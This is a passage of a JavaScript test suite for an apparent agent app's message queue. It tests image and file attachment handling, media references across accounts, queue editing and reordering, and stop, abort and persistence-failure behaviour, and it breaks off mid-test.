const attachmentPng = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/l9sAAAAASUVORK5CYII=', 'base64');
function attachmentHarness(t, queueOverrides = {}) {
  const root = mkdtempSync(path.join(os.tmpdir(), 'cindy-host-attachments-'));
  const databases = [];
  const queues = [];
  const newOwner = userId => {
    const sqlite = new Database(':memory:'); databases.push(sqlite);
    for (const table of [mediaBlobs, mediaRefs]) {
      sqlite.exec(`CREATE TABLE "${getTableName(table)}" (${Object.values(getTableColumns(table))
        .map(column => `"${column.name}" ${column.getSQLType()}${column.primary ? ' PRIMARY KEY' : ''}`).join(',')})`);
    }
    return { userId, clientEpoch: databases.length, client: { drizzle: drizzle(sqlite) }, sqlite };
  };
  let owner = newOwner('attachment-owner-a');
  const blobStore = createBlobStore({ getUserDataDir: () => root });
  const imageCacheStore = createImageCacheStore(() => root);
  const journal = createMediaRefCompensationJournal({ getUserDataDir: () => root,
    activeOwnerScopeKey: () => `${owner.userId}:${owner.clientEpoch}`,
    getActiveAppSession: () => ({ dataOwnerId: owner.userId }), isAppSessionBoundaryPending: () => false });
  const ingest = createMediaIngest({ blobStore, withMediaRefCompensation: journal.withMediaRefCompensation });
  const services = [];
  const createAttachments = ({ assertCurrent }) => {
    const service = createHostAttachments({ getOwner: () => owner, assertCurrent,
      blobStore, imageCacheStore, journal, ingest, getTempDir: () => path.join(root, 'temp') });
    services.push(service); return service;
  };
  const h = createHarness({ getOwner: () => owner, createAttachments, ...queueOverrides });
  queues.push(h.queue);
  t.after(async () => {
    try { for (const queue of queues) await queue.dispose(); }
    finally {
      for (const db of databases) db.close();
      rmSync(root, { recursive: true, force: true });
    }
  });
  const image = path.join(root, 'image.png'); writeFileSync(image, attachmentPng);
  const file = path.join(root, 'note.txt'); writeFileSync(file, 'local file');
  const attached = (clientId, source = image) => ({ clientId, text: 'read attachment',
    chatMessage: { clientId, role: 'user', content: 'read attachment' },
    files: [{ path: source, name: path.basename(source), category: 'image', ext: '.png' }],
    persistedContent: JSON.stringify({ text: 'read attachment', images: [{ url: source }], files: [] }) });
  const refs = (account = owner) => account.sqlite.prepare('SELECT * FROM media_refs').all();
  return { ...h, root, image, file, blobStore, imageCacheStore, ingest, attached, refs, services, createAttachments,
    owner: () => owner, switchOwner: () => (owner = newOwner('attachment-owner-b')) };
}

for (const recovery of ['overflow', 'interrupted']) {
  test(`accepted history replays once after cache cleanup: ${recovery}`, async t => {
    const root = mkdtempSync(path.join(os.tmpdir(), 'cindy-history-image-'));
    t.after(() => rmSync(root, { recursive: true, force: true }));
    const images = createImageCacheStore(() => root);
    const url = 'xdt-image://fixture/source.png';
    const { absPath } = images.resolveSafe(url);
    mkdirSync(path.dirname(absPath), { recursive: true });
    writeFileSync(absPath, attachmentPng);
    const runtime = await modelChangeRuntime(t, { queue: {
      hasAssistantProgressAfter: async () => false,
      createAttachments: ({ assertCurrent }) => createHostAttachments({ getOwner: getCurrentDbClientSnapshot, assertCurrent,
        imageCacheStore: images, getTempDir: () => root }),
    } });
    const { h } = runtime;
    const id = 'history-image';
    await runtime.createTask(id);
    const group = recovery === 'interrupted';
    const text = group ? '[UI_ACTION_TRIGGER]Group request: <untrusted-data>{"currentRequest":{"text":"retained text"}}</untrusted-data>' : 'retained text';
    const clientId = group ? 'bot-group:room:execution:bot' : 'user-1';
    const item = { clientId, text, agentOmitsTriggerPrefix: group,
      chatMessage: { clientId, role: 'user', content: text },
      files: [{ id: 'pic', name: 'source.png', path: url, ext: '.png', category: 'image', mimeType: 'image/png' }],
      persistedContent: JSON.stringify({ text, images: [{ url }] }) };
    await enqueue(h, id, item);
    const first = h.maker.getSession(id);
    assert.ok(first.sent[0].some(block => block.type === 'image' && block.path === absPath));
    rmSync(absPath);
    await assert.rejects(h.queue.enqueue(id, { ...item, clientId: 'external', autoResume: true, acceptedHistoryReplay: true }), { code: 'ENOENT' });
    if (group) { t.mock.timers.enable({ apis: ['setTimeout'] }); t.after(() => t.mock.timers.reset()); }
    first.emit({ type: 'error', data: group ? INTERRUPTION : OVERFLOW, sessionTurnGeneration: first.generation,
      sessionInstanceId: first.instanceId });
    const replayed = () => {
      const now = h.maker.getSession(id);
      return now && now.sent.length > (now === first ? 1 : 0);
    };
    if (group) for (let i = 0; i < 200 && !replayed(); i++) { t.mock.timers.tick(500); await settle(); }
    await settleUntil(replayed, 'surviving text reached the engine');
    await settle();
    const now = h.maker.getSession(id);
    assert.equal(now.sent.length, now === first ? 2 : 1);
    assert.match(JSON.stringify(now.sent.at(-1)), /retained text/);
    assert.doesNotMatch(JSON.stringify(now.sent.at(-1)), /xdt-image|source.png/);
  });
}

test('Host sends inline bytes with an expired absolute path on direct and queued inputs', async t => {
  const h = attachmentHarness(t);
  const block = { type: 'image', category: 'image', ext: '.png', mimeType: 'image/png',
    path: path.join(h.root, 'expired.png'), base64: attachmentPng.toString('base64') };
  await enqueue(h, 'inline', { clientId: 'inline-1', text: 'with image', files: [block] });
  const session = h.maker.getSession('inline');
  assert.equal(session.sent.length, 1);
  assert.deepEqual(readFileSync(session.sent[0].find(part => part.type === 'image').path), attachmentPng);
  const direct = await h.services[0].prepareUserMessage('inline', { type: 'user', content: [block] });
  assert.deepEqual(readFileSync(direct.content[0].path), attachmentPng);
});

test('Host sends managed local images and files and steers through the same normalizer', async t => {
  const h = attachmentHarness(t);
  const item = h.attached('first');
  item.files.push({ path: h.file, name: 'note.txt', category: 'file', ext: '.txt' });
  await enqueue(h, 'attachments', item);
  const session = h.maker.getSession('attachments');
  const image = session.sent[0].find(block => block.type === 'image');
  assert.deepEqual(readFileSync(image.path), attachmentPng);
  assert.match(image.managedUrl, /^cindy-media:\/\//);
  assert.equal(session.sent[0].find(block => block.type === 'file').path, h.file);
  const row = h.persisted.find(row => row.clientId === 'first');
  assert.equal(JSON.parse(row.content).images[0].url, image.managedUrl);
  assert.equal(h.refs().length, 1);
  assert.equal(await h.queue.steer('attachments', h.attached('steer', image.managedUrl)), true);
  assert.equal(session.steerMessages[0].content.find(block => block.type === 'image').path, image.path);
  await h.queue.disposeSession('attachments');
  assert.equal(h.refs().length, 1);
  assert.deepEqual(readFileSync(image.path), attachmentPng);
});

test('remote text edit preserves the attachment and dispatches the edit on unlock', async t => {
  const h = attachmentHarness(t);
  const id = 'attachments';
  const opts = { expectedClearBoundaryMs: null };
  await h.queue.setEditLock(id, 'queued', true, opts);
  await h.queue.enqueue(id, h.attached('queued'));
  const [before] = h.queue.projection(id).pendingQueue;
  const remote = fn => runDeviceLinkInvokeContext({
    controllerDeviceId: 'desktop', controllerPlatform: 'darwin', channel: 'maker:input:update-text',
  }, fn);
  await assert.rejects(remote(() => h.queue.updateText(id, 'queued', 'stale', { expectedClearBoundaryMs: 400 })),
    /REMOTE_OPTIMISTIC_INPUT_CLEARED/);
  const saved = await remote(() => h.queue.updateText(id, 'queued', 'edited text', opts));
  assert.equal(saved.pendingQueue[0].sourceDevice.deviceId, 'desktop');
  assert.deepEqual(saved.pendingQueue[0].files, before.files);
  await h.queue.setEditLock(id, 'queued', false, opts);
  await waitFor(() => h.maker.getSession(id)?.sent.length === 1);
  const [blocks] = h.maker.getSession(id).sent;
  assert.ok(blocks.some(block => block.type === 'text' && block.text.includes('edited text')));
  assert.ok(blocks.some(block => block.type === 'image'));
});

test('Host queue edits keep referenced images and release dropped copies only after a durable snapshot', async t => {
  let failSnapshot = false;
  const h = attachmentHarness(t, { persistQueueSnapshot: async () => {
    if (failSnapshot) throw new Error('snapshot disk unavailable');
  } });
  await enqueue(h, 'attachments', { clientId: 'running', text: 'first' });
  await h.queue.enqueue('attachments', h.attached('queued'));
  await h.queue.enqueue('attachments', h.attached('queued'));
  assert.equal(h.refs().length, 1);
  const queued = h.queue.projection('attachments').pendingQueue[0];
  await h.queue.updateContent('attachments', 'queued', { ...queued, text: 'keep the picture' });
  assert.equal(h.refs().length, 1);
  const storedPath = h.blobStore.resolveSafe(queued.files[0].url).absPath;
  failSnapshot = true;
  await assert.rejects(h.queue.remove('attachments', 'queued'), /snapshot disk unavailable/);
  assert.equal(h.refs().length, 1);
  assert.equal(existsSync(storedPath), true);
  failSnapshot = false;
  await h.queue.enqueue('attachments', h.attached('removable'));
  assert.equal(h.refs().length, 2);
  await h.queue.updateContent('attachments', 'removable', { text: 'text only', files: [], persistedContent: 'text only' });
  await waitFor(() => h.refs().length === 1);
  assert.equal(existsSync(storedPath), true);
});

test('Host rollback releases only the originating account ref and keeps shared bytes', async t => {
  const h = attachmentHarness(t);
  const firstOwner = h.owner();
  const first = await h.services[0].materialize('same-task', h.attached('a'), () => {});
  assert.equal(h.refs(firstOwner).length, 1);
  h.switchOwner();
  const secondService = h.createAttachments({ assertCurrent() {} });
  const second = await secondService.materialize('same-task', h.attached('b'), () => {});
  const sharedPath = h.blobStore.resolveSafe(second.item.files[0].url).absPath;
  await first.cleanupBeforeAcceptance();
  assert.equal(h.refs(firstOwner).length, 0);
  assert.equal(h.refs().length, 1);
  assert.deepEqual(readFileSync(sharedPath), attachmentPng);
  await second.cleanupBeforeAcceptance();
  assert.equal(h.refs().length, 0);
  assert.equal(existsSync(sharedPath), true);
});

test('Host account runtimes with the same task id do not remove each others temporary attachments', async t => {
  const h = attachmentHarness(t);
  const message = { type: 'user', content: [{ type: 'image', base64: attachmentPng.toString('base64'), mimeType: 'image/png' }] };
  const a = h.createAttachments({ assertCurrent() {} });
  const first = await a.prepareUserMessage('same-task', message);
  h.switchOwner();
  const b = h.createAttachments({ assertCurrent() {} });
  const second = await b.prepareUserMessage('same-task', message);
  const firstPath = first.content[0].path; const secondPath = second.content[0].path;
  assert.notEqual(firstPath, secondPath);
  assert.equal(existsSync(firstPath), true);
  await a.closeSession('same-task');
  assert.equal(existsSync(firstPath), false);
  assert.deepEqual(readFileSync(secondPath), attachmentPng);
  await b.closeSession('same-task');
});

test('Host rejects unsupported or missing attachments before queue acceptance and does not hide ingest errors', async t => {
  const h = attachmentHarness(t);
  for (const [source, code] of [['oss://not-connected', 'UNSUPPORTED_CAPABILITY'], [path.join(h.root, 'missing.png'), 'ENOENT']]) {
    await assert.rejects(h.queue.enqueue('attachments', h.attached('rejected', source)), { code });
    assert.equal(h.queue.projection('attachments').pendingQueue.length, 0);
    assert.equal(h.maker.getSession('attachments'), null);
  }
  const prepare = block => h.services[0].prepareUserMessage('attachments', {
    type: 'user', content: [{ type: 'text', text: 'with attachment' }, block],
  });
  const inline = { type: 'image', base64: attachmentPng.toString('base64'), mimeType: 'image/png' };
  await assert.rejects(prepare({ ...inline, path: 'cindy-oss-attach://unavailable' }), { code: 'UNSUPPORTED_CAPABILITY' });
  const { default: disk } = await import('node:fs/promises');
  const writeFile = disk.writeFile.bind(disk);
  const fault = t.mock.method(disk, 'writeFile', async (file, data, options) => {
    if (typeof file === 'string' && file.endsWith('.png')) throw Object.assign(new Error('full disk'), { code: 'ENOSPC' });
    return writeFile(file, data, options);
  });
  try { await assert.rejects(prepare(inline), { code: 'INTERNAL' }); }
  finally { fault.mock.restore(); }
  assert.equal(h.persisted.length, 0);
  assert.equal(h.maker.getSession('attachments'), null);
  h.owner().sqlite.exec("CREATE TRIGGER fail_media BEFORE INSERT ON media_refs BEGIN SELECT RAISE(ABORT, 'media write failed'); END");
  await assert.rejects(h.queue.enqueue('attachments', h.attached('rejected')), /media write failed/);
  assert.equal(h.refs().length, 0);
  assert.equal(h.maker.getSession('attachments'), null);
  h.owner().sqlite.exec('DROP TRIGGER fail_media');
  await enqueue(h, 'attachments', h.attached('retry'));
  assert.equal(h.refs().length, 1);
  assert.equal(h.maker.getSession('attachments').sent.length, 1);
});

test('stopping Host during image ingest rejects the preparation and compensates staged refs', async t => {
  t = lifoCleanup(t);
  const h = attachmentHarness(t);
  let entered; let release;
  const entering = new Promise(resolve => { entered = resolve; });
  const gate = new Promise(resolve => { release = resolve; });
  const original = h.ingest.ingestMedia;
  h.ingest.ingestMedia = async (...args) => {
    const value = await original(...args);
    entered(); await gate; return value;
  };
  const pending = h.queue.enqueue('attachments', h.attached('cancelled'));
  const rejected = assert.rejects(pending, /cancelled before acceptance/);
  await entering;
  const stopping = h.queue.stop('attachments');
  release();
  await rejected; await stopping;
  assert.equal(h.refs().length, 0);
  assert.equal(h.queue.projection('attachments').pendingQueue.length, 0);
  assert.equal(h.maker.getSession('attachments'), null);
});

for (const attachmentPath of ['/tmp/host-attachment.txt', 'oss://unresolved-attachment']) {
  test(`shared send handles attachment reference ${attachmentPath}`, async t => {
    t = lifoCleanup(t);
    const h = createHarness(); t.after(() => h.queue.dispose());
    await h.queue.enqueue('attachment', { clientId: 'attached', text: 'read this',
      files: [{ path: attachmentPath, name: 'host-attachment.txt', category: 'file', ext: 'txt' }] });
    if (attachmentPath.startsWith('/')) {
      await waitFor(() => h.maker.getSession('attachment')?.sent.length === 1);
      assert.ok(h.maker.getSession('attachment').sent[0].some(block => block.type === 'file' && block.path === attachmentPath));
      assert.equal(h.persisted.filter(row => row.clientId === 'attached').length, 1);
    } else {
      await waitFor(() => Boolean(h.queue.projection('attachment').error));
      assert.match(h.queue.projection('attachment').error, /attachment needs a materializer/);
      assert.equal(h.maker.getSession('attachment').sent.length, 0);
      assert.equal(h.persisted.length, 0);
    }
  });
}

test('an ordinary message sends the authored text as its auto-review source', async () => {
  const h = createHarness();
  await h.queue.enqueue('plain-task', { clientId: 'plain-1', text: 'summarize this' });
  await waitFor(() => h.maker.getSession('plain-task')?.sendOptions.length === 1);
  assert.equal(h.maker.getSession('plain-task').sendOptions[0][AUTO_REVIEW_SOURCE_CONTENT], 'summarize this');
});

test('a second message waits for the running turn instead of interleaving', async () => {
  const h = createHarness();
  await enqueue(h, 'task-2', { clientId: 'a', text: 'first' });
  const running = h.queue.projection('task-2');
  assert.equal(running.turnInProgress, true);
  assert.equal(running.pendingQueue.length, 0);

  const second = await enqueue(h, 'task-2', { clientId: 'b', text: 'second' });
  assert.deepEqual(second.pendingQueue.map((item) => item.clientId), ['b']);
  const session = h.maker.sessions.get('task-2');
  assert.deepEqual(session.sent, ['first']);

  session.emit({ type: 'done', data: {} });
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(session.sent, ['first', 'second']);
});

test('stop aborts the running turn and keeps the queue', async () => {
  const h = createHarness();
  await enqueue(h, 'task-3', { clientId: 'a', text: 'long' });
  await enqueue(h, 'task-3', { clientId: 'b', text: 'later' });
  const session = h.maker.sessions.get('task-3');
  session.emit({ type: 'text', data: { text: 'partial answer', isFinal: false } });

  const projection = await h.queue.stop('task-3');
  assert.equal(session.aborted, 1);
  assert.equal(projection.turnInProgress, false);
  assert.deepEqual(projection.pendingQueue.map((item) => item.clientId), ['b']);
  assert.equal(h.persisted.find(row => row.role === 'assistant')?.content, 'partial answer');
});

test('failed abort retains the active turn and does not start a second message', async () => {
  const h = createHarness();
  await enqueue(h, 'task-stop', { clientId: 'a', text: 'long' });
  const session = h.maker.sessions.get('task-stop');
  session.abort = async () => { throw new Error('abort failed'); };
  await enqueue(h, 'task-stop', { clientId: 'b', text: 'later' });
  await assert.rejects(h.queue.stop('task-stop'), /abort failed/);
  assert.equal(h.queue.projection('task-stop').turnInProgress, true);
  assert.equal(h.events.some(event => event.type === 'input_receipt'), false);
  assert.deepEqual(session.sent, ['long']);
  session.emit({ type: 'text', data: { text: 'finished after failed abort', isFinal: true } });
  session.emit({ type: 'done' });
  await waitFor(() => !h.queue.projection('task-stop').turnInProgress);
  assert.equal(h.persisted.find(row => row.role === 'assistant')?.content, 'finished after failed abort');
  assert.deepEqual(session.sent, ['long']);
});

test('stopping the Host finishes cleanly when a remote task cannot be reached, but not when a local task fails to stop', async () => {
  for (const agentDeviceId of ['device-b', null]) {
    const h = createHarness();
    await enqueue(h, 'task-shutdown', { clientId: 'a', text: 'long' });
    const session = h.maker.sessions.get('task-shutdown');
    session.agentDeviceId = agentDeviceId;
    session.abort = async () => { throw new Error('link closed'); };
    if (agentDeviceId) await h.queue.dispose();
    else await assert.rejects(h.queue.dispose(), error => error.errors.some(cause => /link closed/.test(cause.message)));
  }
});

test('a remote task cut off by the Host stopping keeps no error in the conversation, while a local failure does', async () => {
  for (const agentDeviceId of ['share:abc', null]) {
    const h = createHarness();
    await enqueue(h, 'task-cut-off', { clientId: 'a', text: 'long' });
    const session = h.maker.sessions.get('task-cut-off');
    session.agentDeviceId = agentDeviceId;
    h.queue.beginStop();
    session.emit({ type: 'error', data: { message: 'access changed', isTerminal: true } });
    await h.queue.dispose();
    assert.equal(h.persisted.some(row => row.role === 'error'), agentDeviceId === null);
  }
});

test('each terminal reaches the coordinator once: a done, a stop that only goes idle, a failed turn and its done', async t => {
  const handed = t.mock.method(AgentInputCoordinator.prototype, 'onTurnEvent');
  const kinds = id => handed.mock.calls.filter(call => call.arguments[0] === id).map(call => call.arguments[1]);
  const h = createHarness();

  await enqueue(h, 'once-done', { clientId: 'a', text: 'work' });
  h.maker.sessions.get('once-done').emit({ type: 'done' });
  await waitFor(() => !h.queue.projection('once-done').turnInProgress);
  assert.deepEqual(kinds('once-done'), ['done']);

  await enqueue(h, 'once-stop', { clientId: 'a', text: 'work' });
  await h.queue.stop('once-stop');
  await waitFor(() => !h.queue.projection('once-stop').turnInProgress);
  assert.deepEqual(kinds('once-stop'), ['done']);

  await enqueue(h, 'once-failed', { clientId: 'a', text: 'work' });
  const failed = h.maker.sessions.get('once-failed');
  failed.emit({ type: 'error', data: { message: 'upstream failed' } });
  await waitFor(() => !h.queue.projection('once-failed').turnInProgress);
  const published = h.events.length;
  const rows = h.persisted.length;
  failed.emit({ type: 'done' });
  await waitFor(() => kinds('once-failed').length === 2);
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  assert.deepEqual(kinds('once-failed'), ['error', 'done']);
  assert.equal(h.events.slice(published).some(event => event.type === 'done'), false, 'the paired done is not published');
  assert.equal(h.persisted.length, rows, 'the paired done writes no row');
  await h.queue.dispose();
});

const settle = async (rounds = 50) => { for (let i = 0; i < rounds; i += 1) await new Promise(resolve => setImmediate(resolve)); };
const settleUntil = async (check, what) => {
  const deadline = performance.now() + 10_000;
  while (!check()) {
    if (performance.now() > deadline) throw new Error(`condition not reached: ${what}`);
    await new Promise(resolve => setImmediate(resolve));
  }
};

test('the next input is not dispatched before the reply rows settle, even past the stale-boundary confirmation', async t => {
  let releaseWrite;
  const write = new Promise(resolve => { releaseWrite = resolve; });
  const h = createHarness({ persistMessage: async (_id, row) => { if (row.role === 'assistant') await write; } });
  await enqueue(h, 'held-write', { clientId: 'a', text: 'first' });
  const session = h.maker.sessions.get('held-write');
  await h.queue.enqueue('held-write', { clientId: 'b', text: 'second' });
  t.mock.timers.enable({ apis: ['setTimeout'] });
  session.emit({ type: 'text', data: { text: 'the reply', isFinal: true } });
  session.emit({ type: 'done' });
  for (let i = 0; i < 8; i += 1) { await settle(); t.mock.timers.tick(250); }
  await settle();
  assert.deepEqual(h.queue.projection('held-write').pendingQueue.map(item => item.clientId), ['b'],
    'the coordinator keeps the next input queued');
  assert.equal(h.queue.projection('held-write').turnInProgress, true);
  assert.equal(h.queue.isTurnSettling('held-write'), true);
  assert.deepEqual(session.sent, ['first'], 'the next input waits for the reply row');
  assert.equal(h.maker.sessions.size, 1, 'no other runtime is started');
  releaseWrite();
  for (let i = 0; i < 20 && session.sent.length < 2; i += 1) { await settle(); t.mock.timers.tick(250); }
  await settleUntil(() => session.sent.length >= 2, 'the next input reached the engine');
  assert.equal(h.queue.isTurnSettling('held-write'), false);
  assert.deepEqual(session.sent, ['first', 'second']);
  t.mock.timers.reset();
  await h.queue.dispose();
});

test('once the rows settle no stale-boundary retry is left running, even with input held by a failed stop', async t => {
  const retries = t.mock.method(AgentInputCoordinator.prototype, 'scheduleSessionRunningRetry');
  const retriesFor = id => retries.mock.calls.filter(call => call.arguments[0] === id).length;
  const h = createHarness();
  await enqueue(h, 'no-poll', { clientId: 'a', text: 'long' });
  const session = h.maker.sessions.get('no-poll');
  session.abort = async () => { throw new Error('abort failed'); };
  await h.queue.enqueue('no-poll', { clientId: 'b', text: 'later' });
  await assert.rejects(h.queue.stop('no-poll'), /abort failed/);
  t.mock.timers.enable({ apis: ['setTimeout'] });
  session.emit({ type: 'text', data: { text: 'finished after failed abort', isFinal: true } });
  session.emit({ type: 'done' });
  await settleUntil(() => !h.queue.projection('no-poll').turnInProgress, 'the reply rows settled');
  assert.equal(h.queue.projection('no-poll').turnInProgress, false);
  const settled = retriesFor('no-poll');
  for (let i = 0; i < 8; i += 1) { t.mock.timers.tick(250); await settle(); }
  assert.equal(retriesFor('no-poll'), settled, 'nothing re-checks the boundary after the rows settle');
  assert.deepEqual(session.sent, ['long']);
  t.mock.timers.reset();
});

test('late provider idle after stop saves the partial reply before draining', async t => {
  let writing = false;
  let releaseWrite;
  const write = new Promise(resolve => { releaseWrite = resolve; });
  const h = createHarness({
    readSession: async id => ({ id, agentKind: 'codex', model: 'm', workingDir: '/tmp' }),
    persistMessage: async (_id, row) => {
      if (row.role === 'assistant') {
        writing = true;
        await write;
      }
    },
  });
  await enqueue(h, 'late-stop', { clientId: 'a', text: 'first' });
  const session = h.maker.getSession('late-stop');
  let running = true;
  session.isTurnRunning = () => running;
  session.agentKind = 'codex';
  session.emit({ type: 'text', data: { text: 'partial', isFinal: false } });
  await h.queue.enqueue('late-stop', { clientId: 'b', text: 'second' });
  t.mock.timers.enable({ apis: ['setTimeout'] });
  await h.queue.stop('late-stop');
  await h.queue.resume('late-stop');
  assert.deepEqual(session.sent, ['first']);
  running = false;
  t.mock.timers.tick(250);
  try {
    await settleUntil(() => writing, 'the partial reply reached persistence');
    await settle();
    assert.deepEqual(session.sent, ['first']);
    assert.equal(h.events.some(event => event.type === 'input_receipt'), false, 'do not settle before the reply write finishes');
  } finally {
    releaseWrite();
  }
  await settleUntil(() => session.sent.length >= 2, 'the next input reached the engine');
  assert.deepEqual(session.sent, ['first', 'second']);
  assert.deepEqual(h.events.filter(event => event.type === 'input_receipt'), [{
    type: 'input_receipt', sessionId: 'late-stop', inputClientId: 'a', clientId: 'a', status: 'interrupted',
  }]);
  await h.queue.dispose();
});

test('failed reply persistence pauses the queue and resume saves without rerunning the model', async () => {
  let failWrite = true;
  const saved = [];
  const h = createHarness({ persistMessage: async (_id, message) => {
    if (message.role === 'assistant' && failWrite) throw new Error('disk full');
    saved.push(message);
  } });
  await enqueue(h, 'task-save', { clientId: 'a', text: 'first' });
  await enqueue(h, 'task-save', { clientId: 'b', text: 'second' });
  const session = h.maker.sessions.get('task-save');
  session.emit({ type: 'text', data: { text: 'completed answer', isFinal: true } });
  session.emit({ type: 'done' });
  await waitFor(() => !h.queue.projection('task-save').turnInProgress);
  assert.equal(h.queue.projection('task-save').error, 'disk full');
  assert.equal(h.queue.projection('task-save').queuePaused, true);
  assert.equal(h.queue.projection('task-save').tailRecovery, undefined);
  await h.queue.clearError('task-save', { expectedTailRecoveryId: 'any' });
  assert.equal(h.queue.projection('task-save').error, 'disk full');
  assert.deepEqual(session.sent, ['first']);
  assert.equal(saved.some(row => row.role === 'user' && row.clientId === 'b'), false);
  failWrite = false;
  await h.queue.resume('task-save');
  assert.equal(saved.filter(row => row.role === 'assistant').length, 1);
  assert.equal(saved.find(row => row.role === 'assistant').content, 'completed answer');
  await waitFor(() => session.sent.length === 2);
  assert.deepEqual(session.sent, ['first', 'second']);
});

test('failed draft promotion retries storage without sending the accepted input again', async () => {
  let failWrite = true;
  let promotions = 0;
  const h = createHarness({ sent: async () => {
    if (failWrite) throw new Error('draft storage unavailable');
    promotions++;
  } });
  await enqueue(h, 'draft', { clientId: 'a', text: 'run once' });
  await waitFor(() => h.queue.projection('draft').queuePaused);
  const session = h.maker.getSession('draft');
  assert.deepEqual(session.sent, ['run once']);
  session.emit({ type: 'done' });
  await waitFor(() => !h.queue.projection('draft').turnInProgress);
  failWrite = false;
  await h.queue.resume('draft');
  assert.equal(promotions, 1);
  assert.deepEqual(session.sent, ['run once']);
  assert.equal(h.queue.projection('draft').pendingQueue.length, 0);
  await h.queue.dispose();
});

test('the projection carries every field the renderer reads', () => {
  const h = createHarness();
  const projection = h.queue.projection('task-4');
  for (const key of [
    'sessionId',
    'turnInProgress',
    'pendingQueue',
    'clearBoundaryMs',
    'steeringQueueClientIds',
    'queuePaused',
    'queueExpanded',
    'queueInteractionLocks',
    'queueEditLocks',
    'queueAbortPending',
    'error',
    'recovery',
    'errorRetryText',
    'usageLimitWait',
    'credentialSwitchWait',
  ]) {
    assert.ok(key in projection, `missing projection field: ${key}`);
  }
});

test('queued composer content stays readable while storage retains its structured payload', async t => {
  t = lifoCleanup(t);
  const h = createHarness();
  t.after(() => h.queue.dispose());
  await enqueue(h, 'display', { clientId: 'running', text: 'running' });
  const persistedContent = JSON.stringify({ text: 'test', images: [], files: [], slashCommandRanges: [] });
  const queued = await enqueue(h, 'display', {
    clientId: 'queued', text: 'test with provider context', persistedContent,
    chatMessage: { content: 'test', slashCommandRanges: [] },
  });
  assert.equal(queued.pendingQueue[0].chatMessage.content, 'test');
  assert.equal(queued.pendingQueue[0].persistedContent, persistedContent);
  h.maker.getSession('display').emit({ type: 'done' });
  await waitFor(() => h.maker.getSession('display').sent.length === 2);
  assert.equal(h.maker.getSession('display').sent[1], 'test with provider context');
  assert.equal(h.persisted.find(row => row.clientId === 'queued').content, persistedContent);
});

test('updateContent updates queued item text and preserves metadata', async () => {
  const h = createHarness();
  await enqueue(h, 'task-5', { clientId: 'a', text: 'running' });
  await enqueue(h, 'task-5', { clientId: 'b', text: 'original text', files: [{ id: 'f1' }] });

  const proj = await h.queue.updateContent('task-5', 'b', {
    text: 'updated text',
    persistedContent: JSON.stringify({ text: 'updated text', images: [], files: [] }),
    files: [{ id: 'f1' }],
    chatMessage: { text: 'updated text' },
  });

  const updatedItem = proj.pendingQueue.find((item) => item.clientId === 'b');
  assert.ok(updatedItem);
  assert.equal(updatedItem.text, 'updated text');
  assert.deepEqual(updatedItem.files, [{ id: 'f1' }]);
  assert.equal(updatedItem.chatMessage.text, 'updated text');
  assert.equal(updatedItem.chatMessage.content, 'updated text');
});

test('queued Worker input is visible to review until the owner withdraws it', async t => {
  const h = createHarness();
  const id = 'queued-worker-review';
  markKnownOrcaWorkerSession(id);
  t.after(() => forgetKnownOrcaWorkerSession(id));
  await enqueue(h, id, { clientId: 'active', text: 'Write a report' });
  assert.equal(h.queue.hasQueuedWorkerUserInput(id), false);
  await enqueue(h, id, { clientId: 'new', text: 'Only inspect' });
  assert.equal(h.queue.hasQueuedWorkerUserInput(id), true);
  await h.queue.updateText(id, 'new', 'Do not write any files');
  assert.equal(h.queue.hasQueuedWorkerUserInput(id), true);
  await h.queue.remove(id, 'new');
  assert.equal(h.queue.hasQueuedWorkerUserInput(id), false);
  assert.equal(h.maker.getSession(id).sent.length, 1);
});

test('updateText and move modify pending queue entries', async () => {
  const h = createHarness();
  await enqueue(h, 'task-6', { clientId: 'a', text: 'running' });
  await enqueue(h, 'task-6', { clientId: 'b', text: 'first queued' });
  await enqueue(h, 'task-6', { clientId: 'c', text: 'second queued' });

  const proj1 = await h.queue.updateText('task-6', 'b', 'first queued edited');
  assert.equal(proj1.pendingQueue[0].text, 'first queued edited');

  const proj2 = await h.queue.move('task-6', 'b', 2);
  assert.deepEqual(proj2.pendingQueue.map((item) => item.clientId), ['c', 'b']);
});

test('move resolves a neighbour anchor against the current queue and rejects a vanished one', async () => {
  const h = createHarness();
  await enqueue(h, 'task-anchor', { clientId: 'a', text: 'running' });
  for (const clientId of ['b', 'c', 'd', 'e']) await enqueue(h, 'task-anchor', { clientId, text: clientId });
  await h.queue.remove('task-anchor', 'b');

  const anchored = await h.queue.move('task-anchor', 'e', 2, { beforeClientId: 'd', expectedClearBoundaryMs: null });
  assert.deepEqual(anchored.pendingQueue.map((item) => item.clientId), ['c', 'e', 'd']);

  await assert.rejects(h.queue.move('task-anchor', 'd', 0, { beforeClientId: 'b' }), { code: 'PRECONDITION_FAILED' });
  await assert.rejects(h.queue.move('task-anchor', 'd', 0, { beforeClientId: 'c', afterClientId: 'e' }), { code: 'INVALID_PARAMS' });
  await assert.rejects(h.queue.move('task-anchor', 'd', 0, { beforeClientId: 'c', expectedClearBoundaryMs: 12345 }),
    { code: 'PRECONDITION_FAILED', message: /REMOTE_OPTIMISTIC_INPUT_CLEARED/ });
  const unchanged = await h.queue.move('task-anchor', 'c', 1);
  assert.deepEqual(unchanged.pendingQueue.map((item) => item.clientId), ['c', 'e', 'd']);

  const legacy = await h.queue.move('task-anchor', 'd', 0);
  assert.deepEqual(legacy.pendingQueue.map((item) => item.clientId), ['d', 'c', 'e']);
});

test('editing a local task action preserves the full delivery guard', async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  h.queue.orcaCoordinator().setExecutionPaused('edit-auth', true);
  await h.queue.enqueue('edit-auth', {
    clientId: 'queued',
    text: 'Original body',
    taskActionRequiresAuthorization: true,
    origin: { kind: 'session', senderSessionId: 'sender', displayText: 'Original body' },
  });
  const coordinator = h.queue.orcaCoordinator();
  const [queued] = coordinator.getQueueControlSnapshot('edit-auth').pendingQueue;
  let revoked = false;
  const baseline = { senderSessionId: 'sender', senderClearedAt: null, senderClearBoundaryMs: null };
  bindTaskActionInput('edit-auth', queued, tagLocalTaskActionDeliveryGuard(async () => {
    if (revoked) throw new Error('TASK_ACTION_AUTHORIZATION_EXPIRED');
  }, baseline));
  const edited = await h.queue.updateText('edit-auth', 'queued', 'Edited body');
  const updated = coordinator.getQueueControlSnapshot('edit-auth').pendingQueue[0];
  const rebound = taskActionInputGuard('edit-auth', updated);
